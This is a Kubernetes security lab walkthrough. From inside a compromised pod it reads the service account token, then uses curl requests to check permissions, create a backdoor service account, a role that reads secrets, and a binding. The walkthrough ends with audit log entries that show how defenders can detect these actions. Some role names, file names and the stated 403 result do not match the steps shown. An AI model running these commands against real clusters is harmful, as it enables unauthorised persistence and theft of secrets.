---
title: "Kubernetes: Understanding the Basics"
weight: 4
summary: "Stand up a kind cluster, get a shell in a pod, talk to the API server with the pod's own token, then see what an over-permissioned service account changes."
format: "Walkthrough"
---

## Create the cluster

```text
kind create cluster --name lab
```

Creates the docker container that acts as a physical node.

Create a yaml file to have the cluster create 2 worker nodes in additional to the control-plane which is always created:

```yaml
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
nodes:
  - role: control-plane
  - role: worker
  - role: worker
```

![screenshot](images/image4.png)

![screenshot](images/image8.png)

![screenshot](images/image5.png)

## Deploy a workload

Now that these worker nodes are provisioned, we can now provision container images. In this case we will provision a basic apache web server.

![screenshot](images/image6.png)

Now that the containers are provisioned, we can remote in to determine what an attacker would have access to if they were to ever compromise the apache server and gain hands on keyboard.

![screenshot](images/image2.png)

## Talk to the API server from inside the pod

Now that we have proven execution on the apache server, we can attempt to talk the kube-apiserver to enumerate the cluster and potentially find other pods, secrets, deployments, etc.

In order to do this, we need to obtain the pod's cert, token, and namespace. These can be found in the path of `/var/run/secrets/kubernetes.io/serviceaccount/`:

**ca.crt**

![screenshot](images/image10.png)

**Namespace**

![screenshot](images/image9.png)

**Token**

Read `token` from the same path.

Now that we have all of the information we need in order to authenticate and talk to the kube-apiserver, lets make our curl requests.

![screenshot](images/image11.png)

![screenshot](images/image3.png)

> **resourceRules**
>
> - create → selfsubjectaccessreviews, selfsubjectrulesreviews (authorization.k8s.io)
> - create → selfsubjectreviews (authentication.k8s.io)
>
> **nonResourceRules**
>
> - get → /api, /api/\*, /apis, /apis/\*, /healthz, /livez, /openapi, /openapi/\*, /readyz, /version, /version/
> - get → /.well-known/openid-configuration (+ trailing slash), /openid/v1/jwks (+ trailing slash)
> - get → /healthz, /livez, /readyz, /version, /version/

### Self subject rules review

Allows you to see what verbs you have access to.

```text
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST \
  https://kubernetes.default.svc/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"default"}}'
```

A successful attempt would look similar to:

```json
{
  "kind": "SelfSubjectRulesReview",
  "apiVersion": "authorization.k8s.io/v1",
  "metadata": {
    "creationTimestamp": null
  },
  "spec": {},
  "status": {
    "resourceRules": [
      {
        "verbs": ["create"],
        "apiGroups": ["authorization.k8s.io"],
        "resources": ["selfsubjectaccessreviews", "selfsubjectrulesreviews"]
      },
      {
        "verbs": ["create"],
        "apiGroups": ["authentication.k8s.io"],
        "resources": ["selfsubjectreviews"]
      }
    ],
    "nonResourceRules": [
      {
        "verbs": ["get"],
        "nonResourceURLs": ["/api", "/api/*", "/apis", "/apis/*", "/healthz", "/livez", "/openapi", "/openapi/*", "/readyz", "/version", "/version/"]
      },
      {
        "verbs": ["get"],
        "nonResourceURLs": ["/.well-known/openid-configuration", "/.well-known/openid-configuration/", "/openid/v1/jwks", "/openid/v1/jwks/"]
      },
      {
        "verbs": ["get"],
        "nonResourceURLs": ["/healthz", "/livez", "/readyz", "/version", "/version/"]
      }
    ],
    "incomplete": false
  }
}
```

Depending on what role is bound to the service account of the container, results may vary wildly. In this example we received a 403 because the default service account has very little to no permissions.

In this next section of the lab, we will review what an over permissioned service account association to a container will look like.

## Over-permissioned service account

Now we will provision a highly provisioned service account at the default namespace level.

### Create the SA

```text
kubectl create serviceaccount webapp-sa -n default
```

### Role YAML file

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: webapp-sa
  namespace: default
rules:
  - apiGroups: ["*"]
    resources: ["*"]
    verbs: ["*"]
```

### Create the role

```text
kubectl apply -f namespace-admin-role.yaml
```

### Create a role binding

```text
kubectl create rolebinding webapp-is-namespace-admin \
  --role=namespace-admin \
  --serviceaccount=default:webapp-sa \
  -n default
```

### Apply your changes

```text
kubectl apply -f priv_role.yaml -f apache.yaml
```

Now this our newly applied changes, we can run the same commands and review the output, most notably for resource rules

![screenshot](images/image1.png)

```json
"status": {
  "resourceRules": [
    {
      "verbs": ["create"],
      "apiGroups": ["authorization.k8s.io"],
      "resources": ["selfsubjectaccessreviews", "selfsubjectrulesreviews"]
    },
    {
      "verbs": ["create"],
      "apiGroups": ["authentication.k8s.io"],
      "resources": ["selfsubjectreviews"]
    },
    {
      "verbs": ["*"],
      "apiGroups": ["*"],
      "resources": ["*"]
    }
  ],
```

This concludes our lab as intro to kubernetes and how RBAC applies through namespaces.

## Attacker follow-up commands

Now that we have a basic proof of concept with an overprovisioned role, here is an example of the commands me as the attacker would run if I was able to validate my permissions with a self subject review.

### SA creation

```text
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST \
  https://kubernetes.default.svc/api/v1/namespaces/default/serviceaccounts \
  -d '{"apiVersion":"v1","kind":"ServiceAccount","metadata":{"name":"backdoor-sa"}}'
```

### Role creation

```text
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST \
  https://kubernetes.default.svc/apis/rbac.authorization.k8s.io/v1/namespaces/default/roles \
  -d '{
    "apiVersion":"rbac.authorization.k8s.io/v1",
    "kind":"Role",
    "metadata":{"name":"backdoor-role","namespace":"default"},
    "rules":[{"apiGroups":[""],"resources":["secrets"],"verbs":["get","list"]}]
  }'
```

### Role binding

```text
curl -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST \
  https://kubernetes.default.svc/apis/rbac.authorization.k8s.io/v1/namespaces/default/rolebindings \
  -d '{
    "apiVersion":"rbac.authorization.k8s.io/v1",
    "kind":"RoleBinding",
    "metadata":{"name":"backdoor-binding","namespace":"default"},
    "roleRef":{"apiGroup":"rbac.authorization.k8s.io","kind":"Role","name":"backdoor-role"},
    "subjects":[{"kind":"ServiceAccount","name":"backdoor-sa","namespace":"default"}]
  }'
```

## Audit log entries

All the events posted below have a response status of 201

**Service account**

```json
"userAgent": "curl/8.14.1",
"objectRef": {
  "resource": "serviceaccounts",
  "namespace": "default",
  "name": "backdoor-sa",
  "apiVersion": "v1"
},
"responseStatus": {
  "metadata": {},
  "code": 201
},
```

**Role**

```json
"userAgent": "curl/8.14.1",
"objectRef": {
  "resource": "roles",
  "namespace": "default",
  "name": "backdoor-role",
  "apiGroup": "rbac.authorization.k8s.io",
  "apiVersion": "v1"
},
"responseStatus": {
  "metadata": {},
  "code": 201
},
"requestObject": {
  "kind": "Role",
  "apiVersion": "rbac.authorization.k8s.io/v1",
  "metadata": {
    "name": "backdoor-role",
    "namespace": "default",
    "creationTimestamp": n
```

**Role binding**

```json
"userAgent": "curl/8.14.1",
"objectRef": {
  "resource": "rolebindings",
  "namespace": "default",
  "name": "backdoor-binding",
  "apiGroup": "rbac.authorization.k8s.io",
  "apiVersion": "v1"
},
"responseStatus": {
  "metadata": {},
  "code": 201
},
"requestObject": {
  "kind": "RoleBinding",
  "apiVersion": "rbac.authorization.k8s.io/v1",
  "metadata": {
    "name": "backdoor-binding",
    "namespace": "default",
    "creationTimestamp": null
  },
```

As you can see above these were created via curl, and this entry below was created via the node where kind is running, hence the user agent

```json
"userAgent": "kubectl/v1.37.1 (linux/amd64) kubernetes/f78e722",
"objectRef": {
  "resource": "serviceaccounts",
  "namespace": "default",
  "name": "test123",
  "apiVersion": "v1"
},
"responseStatus": {
  "metadata": {},
  "code": 201
},
"requestReceivedTimestamp": "2026-11-27T22:13:34.131701Z",
"stageTimestamp": "2026-11-27T22:13:34.135476Z",
"annotations": {
  "authorization.k8s.io/decision": "allow",
  "authorization.k8s.io/reason": "RBAC: allowed by ClusterRoleBinding \"kubeadm:cluster-admins\" of ClusterRole \"cluster-admin\" to Group \"kubeadm:cluster-admins\""
}
```
